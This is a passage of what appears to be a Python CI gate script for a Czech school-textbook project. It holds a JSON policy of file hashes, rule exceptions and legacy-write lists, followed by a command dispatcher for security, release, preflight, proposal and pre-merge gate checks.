    ".github/workflows/skolni-v0863-stabilizace-r1.yml": "6fe858690afb3c2792649d3f674d3c447f2ee2b1decfd2c87839ba8137ad6c4c",
    ".github/workflows/skolni-v0863-stabilizace-r2.yml": "1bc80ef0b63122fd21799da1b0e8b0f41eb122970d312b3d6980866d7fac1fe4",
    ".github/workflows/skolni-v0863-stabilizace-r3.yml": "5ca0740896a65fe125fb9fd97ff0dc6d5628edce3b16532ce4e877e1cf17dee8",
    ".github/workflows/skolni-v0863-stabilizace-r4.yml": "fcd9c9690819639143d4a574e366b55332a13f659e8d7b4ddd2a5c8f77da556a",
    ".github/workflows/skolni-v0871-navigace.yml": "9d2ed2b5814e7e16a31ea354fae341868fce2129ad601f940580201660a7578b",
    ".github/workflows/skolni-v0872-student.yml": "c51db798d041916033d1cab1605b0b815db9682235c9ba95d67b0d026e6e6dd7",
    ".github/workflows/skolni-v0873-ctecka.yml": "9dfa15a912b9b860c9ecabe269aff4d05e09e8c106d755745405ca9cb2a81d23",
    ".github/workflows/skolni-v0874-media.yml": "d5814f33e9dd417ceba735dd5a9b1023dd6c9a6d02d0e8370bfabc648fb3d961",
    ".github/workflows/skolni-v0875-plany.yml": "aa149d51783e73530a1f9ad6240432967c4bfc4fd42826ba2bdf2804f7eba7eb",
    ".github/workflows/skolni-v0876-tyden.yml": "0b2c9056607e6fbe2555c03d23f0f9f7284c41ffec330c44360f95e921f81c5e",
    "ci/legacy.py": "27db2fc829a91dc5f25c892aa763ab0012c9a6edf5c3fc2c7dc692b06e9dc128",
    "ci/legacy_tests.py": "b6002c9cfc45e98defae59f6ca82d0d213fdf7e725e1837eac1717fc14aaf6f1",
    "ci/links.py": "edb6492cf4d0d2016f87d90872e969f852b0378af2e74ef8f554ff85b7793a39",
    "ci/links_tests.py": "f4a0562b688f794092e5eaf5ffd9de9a118fa09e6f2388adb031af0b19e39ef9",
    "ci/pdf-probe/points.py": "3a05dfb42cd22aa72f03651a61852389b00219bdcaf1bb8a03326bd4ea68edc6",
    "ci/pdf-probe/run.sh": "b3d6facfb58525c665f1f65c47e19fae78b999e7bc5cbffd2f56aff1cc02ee5c",
    "ci/pdf.py": "c9a3502bf1deebe5864d55d6b966bdc0fe929537f150cd15fbd71d196646b543",
    "ci/pdf_tests.py": "fcb282f181c24ce6bdf7bcd2981367f0455b08ab40454dadb3de5a450c5d648b",
    "ci/polish.py": "343cba6bc9a3ebb433be7afe042e921be904293025a12d47fa459684a065d1c6",
    "ci/polish_tests.py": "ab48868d797cfef33cb442c6ce315e50567b9b5a537d89461fad90e864fb8307",
    "ci/split.py": "57af6e2ee06ea24c3bb6daac01874d9c53768247948df41841e5739b5ae470e1",
    "fers/test.py": "0b6d65319807e95e3d8de5b7b24f842793f11dfd0e8e374d202fc8af5007541e",
    "media/patch.py": "044b1febc358e887692b0eef85b7c5d754a142c36dfde332e6ccc1291cd3e1d5",
    "media/publication.py": "91d9d00e9fc1c7d14b5f5a338036f45c105ffc88232718c001c6ddd7c10c4ae3",
    "media/release_guard.py": "c5d80b970b0264dbead03b629f9ddf13b9c893d4a029093995a1a2f68f2fda94",
    "media/test_media.py": "a070de5d66afa3c97e5b68b3fcc0fe6c02e59c8f02785ab61ca97f639ec35e28",
    "media/test_publication.py": "a7c87f0d62e9ffb943c787afa3c0a1237ac5abcccfa557aa197923f93a16fded",
    "media/test_release_guard.py": "84af6a014156b6d7bcba8b1d06a32bbc6a3d62f6547892b8ad31ffcb298cc116",
    "media/tests.py": "6c64c0f8325cc104e0fe053a5517a4e3403a8ff9bfd1620f6b51a9bea8f89fd1",
    "navigation/patch.py": "ba758ea4d94e6c5c2771519a9e4108c19ea98c3dbb7caa96d2da429efd1213a3",
    "navigation/prepare_tests.py": "ec3885bc91cb2cdef69722d580c923d3e70bdfe112a195383956274e132fef38",
    "navigation/test_navigation.py": "330686d2996a53324d2193b33f8721ae97d074072adca6afc78922a889a00a0e",
    "plans/patch.py": "3cca92114686ce19602d42d7c373c313406c61de79a73d27fca8c4b49b27b268",
    "plans/test_school.py": "a1d4e26b10361a6190512841c5f7ecf24349297f093eee389f14aa7562d7bcb2",
    "plans/tests.py": "6b14ab21f997633c24e65ef21346c2c26ad5b5a9eb716c66b6a19f7540151f26",
    "reader/patch.py": "f8d1323ddbd5a664b4cfa17e1c4288cfd4990e926c7b81831f7feca70edb6624",
    "reader/tests.py": "52767a473e177993dd18344d37b657fa1fa429d75506f3586fb44fd063f35ec4",
    "student/extract.py": "8b9b36abc4de4c2f74a275ff4c03d3c94e22b816a8ab6cf31c49cb13913d82f2",
    "student/patch.py": "c83073d7435ecc9c5a4e26bded0967ca42d0343eb3bcdbfa3ab072a2db6bf7f1",
    "student/test_student.py": "dbb99948e669e7f28de90547b2da6bb71a6d9511fff061a6982a7207edb884d7",
    "student/tests.py": "7ef00371905b6bf87efd3051cce87ee33f2bdae7f3e4482ab2cbe8e80c2bd002",
    "weekly/check.sh": "6938417d6f66c1ba64103e95a50d3b6ef05c7b1a212995ce61aa3a73ffd2fa78",
    "weekly/patch.py": "b09437177f595da3c71a95711e5b2fb7567a1408c102b9b066f63190fb8558e4",
    "weekly/tests.py": "76e2432cfc4728f83e67acc645a937fafe9c44787706943f0b11e7c23ac73d5b"
  },
  "self": [
    "fers/check.py"
  ],
  "exceptions": {
    ".github/workflows/book-upgrades.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/build.ymlbuild-old.txt": [
      "SEC-04"
    ],
    ".github/workflows/pdf-probe.yml": [
      "SEC-05"
    ],
    ".github/workflows/project-rules-guard.yml": [
      "SEC-05"
    ],
    ".github/workflows/release-0877.yml": [
      "SEC-04"
    ],
    ".github/workflows/release-0878.yml": [
      "SEC-04"
    ],
    ".github/workflows/release-0879.yml": [
      "SEC-04"
    ],
    ".github/workflows/release-0880.yml": [
      "SEC-04"
    ],
    ".github/workflows/release-0881.yml": [
      "SEC-04"
    ],
    ".github/workflows/release-0882.yml": [
      "SEC-04"
    ],
    ".github/workflows/skolni-content-builder-v1.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-parallel.yml": [
      "SEC-05"
    ],
    ".github/workflows/skolni-v04-pdf-r2(1).yml": [
      "SEC-04"
    ],
    ".github/workflows/skolni-v04-pdf.yml": [
      "SEC-04"
    ],
    ".github/workflows/skolni-v05-dejepis-pilot(1).yml": [
      "SEC-04"
    ],
    ".github/workflows/skolni-v06-8-predmetu.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v07-univerzalni-ucivo.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v08-zalohy.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v081-obnova.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v082-statistiky.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v083-obtiznost.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v0831-automaticke-testy-r2.yml": [
      "SEC-05"
    ],
    ".github/workflows/skolni-v0831-automaticke-testy.yml": [
      "SEC-05"
    ],
    ".github/workflows/skolni-v084-inteligentni-procvicovani.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v085-obrazkovy-atlas.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v086-interaktivni-ucebnice-r2.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v086-interaktivni-ucebnice.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v0861-ucebnice-mekkysi-r2.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v0861-ucebnice-mekkysi.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v0862-univerzalni-import-r1.yml": [
      "SEC-05"
    ],
    ".github/workflows/skolni-v0862-zverejneni-apk.yml": [
      "SEC-04"
    ],
    ".github/workflows/skolni-v0863-stabilizace-r1.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v0863-stabilizace-r2.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v0863-stabilizace-r3.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v0863-stabilizace-r4.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v0871-navigace.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v0872-student.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v0873-ctecka.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v0874-media.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v0875-plany.yml": [
      "SEC-04",
      "SEC-05"
    ],
    ".github/workflows/skolni-v0876-tyden.yml": [
      "SEC-04",
      "SEC-05"
    ]
  },
  "legacyWrite": [
    ".github/workflows/book-upgrades.yml",
    ".github/workflows/build.ymlbuild-old.txt",
    ".github/workflows/release-0877.yml",
    ".github/workflows/release-0878.yml",
    ".github/workflows/release-0879.yml",
    ".github/workflows/release-0880.yml",
    ".github/workflows/release-0881.yml",
    ".github/workflows/release-0882.yml",
    ".github/workflows/skolni-content-builder-v1.yml",
    ".github/workflows/skolni-v04-pdf-r2(1).yml",
    ".github/workflows/skolni-v04-pdf.yml",
    ".github/workflows/skolni-v05-dejepis-pilot(1).yml",
    ".github/workflows/skolni-v06-8-predmetu.yml",
    ".github/workflows/skolni-v07-univerzalni-ucivo.yml",
    ".github/workflows/skolni-v08-zalohy.yml",
    ".github/workflows/skolni-v081-obnova.yml",
    ".github/workflows/skolni-v082-statistiky.yml",
    ".github/workflows/skolni-v083-obtiznost.yml",
    ".github/workflows/skolni-v084-inteligentni-procvicovani.yml",
    ".github/workflows/skolni-v085-obrazkovy-atlas.yml",
    ".github/workflows/skolni-v086-interaktivni-ucebnice-r2.yml",
    ".github/workflows/skolni-v086-interaktivni-ucebnice.yml",
    ".github/workflows/skolni-v0861-ucebnice-mekkysi-r2.yml",
    ".github/workflows/skolni-v0861-ucebnice-mekkysi.yml",
    ".github/workflows/skolni-v0862-zverejneni-apk.yml",
    ".github/workflows/skolni-v0863-stabilizace-r1.yml",
    ".github/workflows/skolni-v0863-stabilizace-r2.yml",
    ".github/workflows/skolni-v0863-stabilizace-r3.yml",
    ".github/workflows/skolni-v0863-stabilizace-r4.yml",
    ".github/workflows/skolni-v0871-navigace.yml",
    ".github/workflows/skolni-v0872-student.yml",
    ".github/workflows/skolni-v0873-ctecka.yml",
    ".github/workflows/skolni-v0874-media.yml",
    ".github/workflows/skolni-v0875-plany.yml",
    ".github/workflows/skolni-v0876-tyden.yml"
  ],
  "quarantine": [],
  "advisory": [
    "A01",
    "A02",
    "A06",
    "A07",
    "A08"
  ],
  "legacyBlocked": [
    "A03",
    "A04",
    "A05"
  ]
}''')

if __name__ == "__main__":
    if sys.argv[1:] == ["history"]:
        history_security()
        sys.exit(0)
    if sys.argv[1:] == ["security"]:
        security_tests()
        security(SECURITY)
        sys.exit(0)
    if sys.argv[1:] == ["release"]:
        require(os.environ["GITHUB_REPOSITORY"] == REPO and os.environ["GITHUB_REF_TYPE"] == "branch"
                and os.environ["GITHUB_SHA"] == git("rev-parse","HEAD").decode().strip(), "release context")
        kind=distribution(api, os.environ["GITHUB_REF_NAME"], os.environ["GITHUB_SHA"],
                     git("rev-parse","HEAD^{tree}").decode().strip())
        security(SECURITY,kind=="apk")
        sys.exit(0)
    mode, base, *args = sys.argv[1:]
    task, tree = stage(base, maintenance=mode in ("preflight", "gate", "proposal"))
    if mode == "preflight":
        if "maintenance" in task:
            print(json.dumps(maintenance_binding(task, tree, int(os.environ["FERS_PR"])), sort_keys=True))
        print("PREVIEW ONLY — no authority to merge")
        sys.exit(0)
    if mode == "proposal":
        pr, cid = map(int, args)
        comment = api(f"issues/comments/{cid}")
        print(approval(task, tree, pr, comment))
    elif mode == "gate":
        require(os.environ["GITHUB_EVENT_NAME"] == "pull_request"
                and os.environ["GITHUB_REPOSITORY"] == REPO, "CI only")
        branch = target(os.environ["GITHUB_BASE_REF"])
        require(api("git/ref/heads/" + branch)["object"]["sha"] == base, "base moved")
        baseline(api, parse(blob("HEAD", APK))[-1])
        if "routine" not in task:
            verify(task, tree, int(os.environ["FERS_PR"]), os.environ.get("FERS_APPROVAL", ""), api, branch)
        audit = "routine" if "routine" in task else os.environ["FERS_APPROVAL"].split(":", 2)[2]
        print("::notice::" + receipt(os.environ["FERS_PR"], branch, base,
              git("rev-parse", "HEAD").decode().strip(), tree, os.environ["GITHUB_RUN_ID"],
              os.environ["GITHUB_RUN_ATTEMPT"], audit))
        print("HOTOVO — pouze předslučovací kontrola", tree)
    else:
        require(mode == "check", "unknown mode")
